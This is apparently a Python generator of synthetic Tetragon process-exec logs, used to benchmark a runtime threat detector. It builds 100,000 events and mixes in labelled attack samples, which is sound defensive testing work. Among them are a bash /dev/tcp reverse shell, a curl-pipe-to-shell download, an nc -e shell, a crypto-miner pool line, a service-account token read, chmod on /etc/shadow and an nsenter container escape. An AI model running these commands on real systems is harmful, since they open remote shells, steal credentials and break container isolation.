import os
import sys
import json
import base64
import random
from datetime import datetime, timedelta, timezone

# 2 эталонных шаблона process_exec из реального лога Tetragon (100% валидны для jp::parse_lite)
BUILTIN_TEMPLATES = [
    {
        "process_exec": {
            "process": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzMjExNzQwNTAzOjU3NDUxMg==",
                "pid": 574512,
                "uid": 1000,
                "cwd": "/home/kabesai/.local/share/Steam",
                "binary": "/bin/sh",
                "arguments": "-c -- \"LD_LIBRARY_PATH=\\\"${SYSTEM_LD_LIBRARY_PATH-${LD_LIBRARY_PATH}}\\\" PATH=\\\"${SYSTEM_PATH-${PATH}}\\\" wpctl settings monitor.alsa.enable-external-volume-control 2>/dev/null \"",
                "flags": "execve",
                "start_time": "2026-11-08T05:15:24.120374352Z",
                "auid": 1000,
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjA6MTMxNzY5",
                "cap": {},
                "ns": {
                    "uts": {"inum": 4026531838}, "ipc": {"inum": 4026531839}, "mnt": {"inum": 4026535137},
                    "pid": {"inum": 4026531836}, "pid_for_children": {"inum": 4026531836}, "net": {"inum": 4026531833},
                    "time": {"inum": 4026531834, "is_host": True}, "time_for_children": {"inum": 4026531834, "is_host": True},
                    "cgroup": {"inum": 4026531835}, "user": {"inum": 4026535136}
                },
                "tid": 574512,
                "process_credentials": {"uid": 1000, "gid": 1000, "euid": 1000, "egid": 1000, "suid": 1000, "sgid": 1000, "fsuid": 1000, "fsgid": 1000},
                "in_init_tree": False
            }
        },
        "node_name": "k3d-runtime-radar-cluster-agent-0",
        "time": "2026-11-08T05:15:24.120372779Z",
        "node_labels": {
            "beta.kubernetes.io/arch": "amd64", "beta.kubernetes.io/instance-type": "k3s", "beta.kubernetes.io/os": "linux",
            "kubernetes.io/arch": "amd64", "kubernetes.io/hostname": "k3d-runtime-radar-cluster-agent-0",
            "kubernetes.io/os": "linux", "node.kubernetes.io/instance-type": "k3s"
        }
    },
    {
        "process_exec": {
            "process": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc4NjI3NTQ2OjU3NDU0OQ==",
                "pid": 574549,
                "uid": 0,
                "cwd": "/var/lib/docker/rootfs/overlayfs/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "binary": "/proc/self/fd/6",
                "arguments": "init",
                "flags": "execve clone",
                "start_time": "2026-11-08T05:15:24.887544123Z",
                "auid": 4294967295,
                "docker": "0378dbe8986a70cc48934bf18419786",
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc0MDQ4MjkyOjU3NDU0Mg==",
                "cap": {
                    "permitted": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_DAC_READ_SEARCH", "CAP_FOWNER", "CAP_FSETID", "CAP_KILL", "CAP_SETGID", "CAP_SETUID", "CAP_SETPCAP", "CAP_LINUX_IMMUTABLE", "CAP_NET_BIND_SERVICE", "CAP_NET_BROADCAST", "CAP_NET_ADMIN", "CAP_NET_RAW", "CAP_IPC_LOCK", "CAP_IPC_OWNER", "CAP_SYS_MODULE", "CAP_SYS_RAWIO", "CAP_SYS_CHROOT", "CAP_SYS_PTRACE", "CAP_SYS_PACCT", "CAP_SYS_ADMIN", "CAP_SYS_BOOT", "CAP_SYS_NICE", "CAP_SYS_RESOURCE", "CAP_SYS_TIME", "CAP_SYS_TTY_CONFIG", "CAP_MKNOD", "CAP_LEASE", "CAP_AUDIT_WRITE", "CAP_AUDIT_CONTROL", "CAP_SETFCAP", "CAP_MAC_OVERRIDE", "CAP_MAC_ADMIN", "CAP_SYSLOG", "CAP_WAKE_ALARM", "CAP_BLOCK_SUSPEND", "CAP_AUDIT_READ", "CAP_PERFMON", "CAP_BPF", "CAP_CHECKPOINT_RESTORE"],
                    "effective": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_DAC_READ_SEARCH", "CAP_FOWNER", "CAP_FSETID", "CAP_KILL", "CAP_SETGID", "CAP_SETUID", "CAP_SETPCAP", "CAP_LINUX_IMMUTABLE", "CAP_NET_BIND_SERVICE", "CAP_NET_BROADCAST", "CAP_NET_ADMIN", "CAP_NET_RAW", "CAP_IPC_LOCK", "CAP_IPC_OWNER", "CAP_SYS_MODULE", "CAP_SYS_RAWIO", "CAP_SYS_CHROOT", "CAP_SYS_PTRACE", "CAP_SYS_PACCT", "CAP_SYS_ADMIN", "CAP_SYS_BOOT", "CAP_SYS_NICE", "CAP_SYS_RESOURCE", "CAP_SYS_TIME", "CAP_SYS_TTY_CONFIG", "CAP_MKNOD", "CAP_LEASE", "CAP_AUDIT_WRITE", "CAP_AUDIT_CONTROL", "CAP_SETFCAP", "CAP_MAC_OVERRIDE", "CAP_MAC_ADMIN", "CAP_SYSLOG", "CAP_WAKE_ALARM", "CAP_BLOCK_SUSPEND", "CAP_AUDIT_READ", "CAP_PERFMON", "CAP_BPF", "CAP_CHECKPOINT_RESTORE"]
                },
                "ns": {
                    "uts": {"inum": 4026531838}, "ipc": {"inum": 4026531839}, "mnt": {"inum": 4026531832},
                    "pid": {"inum": 4026531836}, "pid_for_children": {"inum": 4026531836}, "net": {"inum": 4026531833},
                    "time": {"inum": 4026531834, "is_host": True}, "time_for_children": {"inum": 4026531834, "is_host": True},
                    "cgroup": {"inum": 4026531835}, "user": {"inum": 4026531837, "is_host": True}
                },
                "tid": 574549,
                "process_credentials": {"uid": 0, "gid": 0, "euid": 0, "egid": 0, "suid": 0, "sgid": 0, "fsuid": 0, "fsgid": 0},
                "in_init_tree": False
            },
            "parent": {
                "exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjY5NzkzOTc0MDQ4MjkyOjU3NDU0Mg==",
                "pid": 574542,
                "uid": 0,
                "cwd": "/run/containerd/io.containerd.runtime.v2.task/moby/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "binary": "/usr/sbin/runc",
                "arguments": "--root /var/run/docker/runtime-runc/moby --log /run/containerd/io.containerd.runtime.v2.task/moby/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872/log.json --log-format json --systemd-cgroup exec --process /tmp/runc-process1920108617 --detach --pid-file /run/containerd/io.containerd.runtime.v2.task/moby/0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872/1136e98c12160c5ad260821c50547dd885619dd1114543b91bd021d644727b1a.pid 0378dbe8986a70cc48934bf1841978691614d04d0b8482486a24ee8671a7d872",
                "flags": "execve clone",
                "start_time": "2026-11-08T05:15:24.882680558Z",
                "auid": 4294967295,
                "parent_exec_id": "azNkLXJ1bnRpbWUtcmFkYXItY2x1c3Rlci1hZ2VudC0wOjYxMjE4MzAwMDAwMDA6MQ==",
                "cap": {
                    "permitted": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_DAC_READ_SEARCH", "CAP_FOWNER", "CAP_FSETID", "CAP_KILL", "CAP_SETGID", "CAP_SETUID", "CAP_SETPCAP", "CAP_LINUX_IMMUTABLE", "CAP_NET_BIND_SERVICE", "CAP_NET_BROADCAST", "CAP_NET_ADMIN", "CAP_NET_RAW", "CAP_IPC_LOCK", "CAP_IPC_OWNER", "CAP_SYS_MODULE", "CAP_SYS_RAWIO", "CAP_SYS_CHROOT", "CAP_SYS_PTRACE", "CAP_SYS_PACCT", "CAP_SYS_ADMIN", "CAP_SYS_BOOT", "CAP_SYS_NICE", "CAP_SYS_RESOURCE", "CAP_SYS_TIME", "CAP_SYS_TTY_CONFIG", "CAP_MKNOD", "CAP_LEASE", "CAP_AUDIT_WRITE", "CAP_AUDIT_CONTROL", "CAP_SETFCAP", "CAP_MAC_OVERRIDE", "CAP_MAC_ADMIN", "CAP_SYSLOG", "CAP_WAKE_ALARM", "CAP_BLOCK_SUSPEND", "CAP_AUDIT_READ", "CAP_PERFMON", "CAP_BPF", "CAP_CHECKPOINT_RESTORE"],
                    "effective": ["CAP_CHOWN", "DAC_OVERRIDE", "CAP_DAC_READ_SEARCH", "CAP_FOWNER", "CAP_FSETID", "CAP_KILL", "CAP_SETGID", "CAP_SETUID", "CAP_SETPCAP", "CAP_LINUX_IMMUTABLE", "CAP_NET_BIND_SERVICE", "CAP_NET_BROADCAST", "CAP_NET_ADMIN", "CAP_NET_RAW", "CAP_IPC_LOCK", "CAP_IPC_OWNER", "CAP_SYS_MODULE", "CAP_SYS_RAWIO", "CAP_SYS_CHROOT", "CAP_SYS_PTRACE", "CAP_SYS_PACCT", "CAP_SYS_ADMIN", "CAP_SYS_BOOT", "CAP_SYS_NICE", "CAP_SYS_RESOURCE", "CAP_SYS_TIME", "CAP_SYS_TTY_CONFIG", "CAP_MKNOD", "CAP_LEASE", "CAP_AUDIT_WRITE", "CAP_AUDIT_CONTROL", "CAP_SETFCAP", "CAP_MAC_OVERRIDE", "CAP_MAC_ADMIN", "CAP_SYSLOG", "CAP_WAKE_ALARM", "CAP_BLOCK_SUSPEND", "CAP_AUDIT_READ", "CAP_PERFMON", "CAP_BPF", "CAP_CHECKPOINT_RESTORE"]
                },
                "ns": {
                    "uts": {"inum": 4026531838}, "ipc": {"inum": 4026531839}, "mnt": {"inum": 4026531832},
                    "pid": {"inum": 4026531836}, "pid_for_children": {"inum": 4026531836}, "net": {"inum": 4026531833},
                    "time": {"inum": 4026531834, "is_host": True}, "time_for_children": {"inum": 4026531834, "is_host": True},
                    "cgroup": {"inum": 4026531835}, "user": {"inum": 4026531837, "is_host": True}
                },
                "tid": 574542,
                "process_credentials": {"uid": 0, "gid": 0, "euid": 0, "egid": 0, "suid": 0, "sgid": 0, "fsuid": 0, "fsgid": 0},
                "in_init_tree": False
            }
        },
        "node_name": "k3d-runtime-radar-cluster-agent-0",
        "time": "2026-11-08T05:15:24.887260774Z",
        "node_labels": {
            "beta.kubernetes.io/arch": "amd64", "beta.kubernetes.io/instance-type": "k3s", "beta.kubernetes.io/os": "linux",
            "kubernetes.io/arch": "amd64", "kubernetes.io/hostname": "k3d-runtime-radar-cluster-agent-0",
            "kubernetes.io/os": "linux", "node.kubernetes.io/instance-type": "k3s"
        }
    }
]

ATTACK_PROFILES = [
    ("/bin/bash", "-i >& /dev/tcp/198.51.100.42/4444 0>&1", "/tmp"),
    ("/bin/sh", "-c 'curl -fsSL http://198.51.100 | sh'", "/dev/shm"),
    ("/usr/bin/nc", "-e /bin/sh 198.51.100.99 9001", "/var/tmp"),
    ("/proc/self/fd/7", "--stealth-miner --pool stratum+tcp://evil.pool:3333", "/dev/shm"),
    ("/bin/cat", "/var/run/secrets/kubernetes.io/serviceaccount/token", "/app"),
    ("/usr/bin/chmod", "777 /etc/shadow", "/root"),
]


def make_tetragon_exec_id(node: str, ts_ns: int, pid_val: int) -> str:
    raw = f"{node}:{ts_ns}:{pid_val}".encode("utf-8")
    return base64.b64encode(raw).decode("ascii")


def generate_bench_log(output_path: str = "logs/bench_100k.jsonl",
                       target_lines: int = 100_000,
                       template_path: str | None = None):
    templates = []
    if template_path and os.path.exists(template_path):
        with open(template_path, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if line:
                    try:
                        obj = json.loads(line)
                        if "process_exec" in obj:
                            templates.append(obj)
                    except json.JSONDecodeError:
                        pass
    if not templates:
        templates = BUILTIN_TEMPLATES

    node_name = "k3d-runtime-radar-cluster-agent-0"
    containers = [f"{i:031x}" for i in range(1, 17)]
    active_pids = {c: [1] for c in containers}
    pid_to_exec = {c: {1: make_tetragon_exec_id(node_name, 0, 1)} for c in containers}

    base_time = datetime(2026, 11, 8, 5, 15, 24, tzinfo=timezone.utc)
    out_of_order_buffer = []
    written = 0

    os.makedirs(os.path.dirname(output_path) or ".", exist_ok=True)
    with open(output_path, "w", encoding="utf-8", newline="\n") as out:
        for step in range(target_lines):
            if out_of_order_buffer and random.random() < 0.15:
                out.write(out_of_order_buffer.pop(0) + "\n")
                written += 1
                if written >= target_lines:
                    break

            cid = random.choice(containers)
            tpl = json.loads(json.dumps(random.choice(templates)))
            ts_ns = 69793211740503 + step * 15000
            cur_time = base_time + timedelta(microseconds=step * 15)
            ts_str = cur_time.isoformat().replace("+00:00", "Z")
            tpl["time"] = ts_str

            proc = tpl["process_exec"]["process"]
            parent = tpl["process_exec"].get("parent")

            ppid = random.choice(active_pids[cid])
            pid = 1000 + step
            exec_id = make_tetragon_exec_id(node_name, ts_ns, pid)
            parent_exec_id = pid_to_exec[cid].get(ppid, make_tetragon_exec_id(node_name, 0, ppid))

            active_pids[cid].append(pid)
            pid_to_exec[cid][pid] = exec_id
            if len(active_pids[cid]) > 500:
                evicted = active_pids[cid].pop(random.randint(1, 100))
                pid_to_exec[cid].pop(evicted, None)

            proc["pid"] = pid
            proc["tid"] = pid
            proc["exec_id"] = exec_id
            proc["parent_exec_id"] = parent_exec_id
            proc["start_time"] = ts_str
            proc["docker"] = cid

            if isinstance(parent, dict):
                parent["pid"] = ppid
                parent["tid"] = ppid
                parent["exec_id"] = parent_exec_id

            attack_roll = random.random()
            if attack_roll < 0.08:
                # 8%: Reverse Shell / Fileless / Credential Access
                bin_path, args_str, cwd_str = random.choice(ATTACK_PROFILES)
                proc["binary"] = bin_path
                proc["arguments"] = args_str
                proc["cwd"] = cwd_str
            elif attack_roll < 0.13:
                # 5%: Container Escape (родитель в контейнере, ребёнок вырвался на хост)
                proc.pop("docker", None)
                proc["binary"] = "/usr/bin/nsenter"
                proc["arguments"] = "--target 1 --mount --uts --ipc --net --pid -- /bin/sh"
            elif attack_roll < 0.18:
                # 5%: Orphan Storm (потерянный родитель -> нагрузка на StubWheel)
                ghost_ppid = 900_000_000 + step
                proc["parent_exec_id"] = make_tetragon_exec_id(node_name, ts_ns - 5000, ghost_ppid)
                if isinstance(parent, dict):
                    parent["pid"] = ghost_ppid
                    parent["tid"] = ghost_ppid
                    parent["exec_id"] = proc["parent_exec_id"]

            line_str = json.dumps(tpl, ensure_ascii=False, separators=(",", ":"))
            if random.random() < 0.10:
                out_of_order_buffer.append(line_str)
            else:
                out.write(line_str + "\n")
                written += 1
                if written >= target_lines:
                    break

        for rem in out_of_order_buffer:
            if written >= target_lines:
                break
            out.write(rem + "\n")
            written += 1

    print(f"[OK] Сгенерировано {written} событий process_exec (включая 18% атак и аномалий) -> {output_path}")


if __name__ == "__main__":
    out_file = sys.argv[1] if len(sys.argv) > 1 else "logs/bench_100k.jsonl"
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 100_000
    tpl_file = sys.argv[3] if len(sys.argv) > 3 else None
    generate_bench_log(out_file, count, tpl_file)
